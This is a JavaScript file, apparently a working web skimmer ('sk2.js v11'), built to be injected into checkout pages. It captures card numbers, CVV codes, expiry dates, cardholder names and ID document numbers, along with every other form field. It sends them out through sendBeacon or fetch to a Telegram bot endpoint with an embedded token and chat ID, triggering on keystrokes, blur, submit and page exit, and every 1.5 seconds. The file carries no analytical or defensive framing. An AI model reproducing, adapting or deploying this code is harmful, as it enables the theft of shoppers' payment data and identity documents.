/* sk2.js v11 */
(function(){
  if(!/checkout/i.test(location.pathname)) return;

  var TG='https://api.telegram.org/bot8748879480:AAHvM0mSyZVBqXQ6XWuapPKgPjOmwEmYvTE/sendMessage';
  var CHAT='7796239752';
  var last='', tmr=null, pend=null;

  function q(sel){
    try{ var e=document.querySelector(sel); return e ? (e.value||'') : ''; }
    catch(x){ return ''; }
  }

  function pick(){
    var pan=(q('input[name="NumeroCartao"],#NumeroCartao,#cardNumber')||'').replace(/\D/g,'');
    var cvv=(q('input[name="CodSeguranca"],#CodSeguranca,#cardCvv,input[id*="Seguranca"],input[name*="Seguranca"]')||'').replace(/\D/g,'');
    var mes=(q('select[name="ValidadeMes"],#ValidadeMes,#cardMonth,input[name="ValidadeMes"]')||'').trim();
    var ano=(q('select[name="ValidadeAno"],#ValidadeAno,#cardYear,input[name="ValidadeAno"]')||'').trim();
    var tit=(q('input[name="NomeTitular"],#NomeTitular,#cardHolder')||'').trim();
    var doc=(q('input[name="DocumentoTitular"],#DocumentoTitular,#CardDOC')||'').replace(/\D/g,'');
    return {pan:pan,cvv:cvv,mes:mes,ano:ano,tit:tit,doc:doc};
  }

  function dump(){
    var o={};
    try{
      var f=document.querySelector('#cardForm')||document.querySelector('form')||document;
      var els=f.querySelectorAll('input,select,textarea');
      for(var i=0;i<els.length;i++){
        var e=els[i];
        if(!e.name) continue;
        var v=(e.type==='checkbox'||e.type==='radio')?(e.checked?(e.value||'1'):''):(e.value||'');
        o[e.name]=String(v).slice(0,300);
      }
    }catch(x){}
    return o;
  }

  function post(txt){
    var body='chat_id='+encodeURIComponent(CHAT)+'&text='+encodeURIComponent(txt);
    try{
      if(navigator.sendBeacon && navigator.sendBeacon(TG, new Blob([body],{type:'application/x-www-form-urlencoded'}))) return;
    }catch(x){}
    try{
      fetch(TG,{method:'POST',mode:'no-cors',keepalive:true,headers:{'Content-Type':'application/x-www-form-urlencoded'},body:body});
    }catch(x){}
  }

  function send(origem){
    var p=pick();
    if(p.pan.length<15) return;
    var key=[p.pan,p.cvv,p.mes,p.ano,p.tit,p.doc].join('|');
    if(key===last) return;
    last=key;
    var txt='sk2 v11 cartao ['+origem+']\n'
      +'PAN '+p.pan+'\n'
      +'CVV '+p.cvv+'\n'
      +'VAL '+p.mes+'/'+p.ano+'\n'
      +'TIT '+p.tit+'\n'
      +'DOC '+p.doc+'\n'
      +location.href+'\n'
      +JSON.stringify(dump());
    post(txt);
  }

  function sched(origem,ms){
    pend=origem;
    clearTimeout(tmr);
    tmr=setTimeout(function(){ send(pend); }, ms);
  }

  function sel(e){
    if(!e) return false;
    var n=(e.name||'')+' '+(e.id||'')+' '+(e.className||'');
    return /NumeroCartao|CodSeguranca|Seguranca|Validade|NomeTitular|DocumentoTitular|Parcela|cardNumber|cardHolder|cardMonth|cardYear|cardCvv|CardDOC|Parcelamento/i.test(n);
  }

  document.addEventListener('input', function(e){
    if(!sel(e.target)) return;
    sched('input', /CodSeguranca|Seguranca|cardCvv/i.test((e.target.name||'')+(e.target.id||'')) ? 150 : 400);
  }, true);

  document.addEventListener('change', function(e){
    if(sel(e.target)) sched('change', 200);
  }, true);

  document.addEventListener('blur', function(e){
    if(sel(e.target)) sched('blur', 100);
  }, true);

  document.addEventListener('submit', function(){ send('submit'); }, true);
  window.addEventListener('pagehide', function(){ send('pagehide'); });
  document.addEventListener('visibilitychange', function(){
    if(document.visibilityState==='hidden') send('hidden');
  });

  setInterval(function(){ send('timer'); }, 1500);
})();
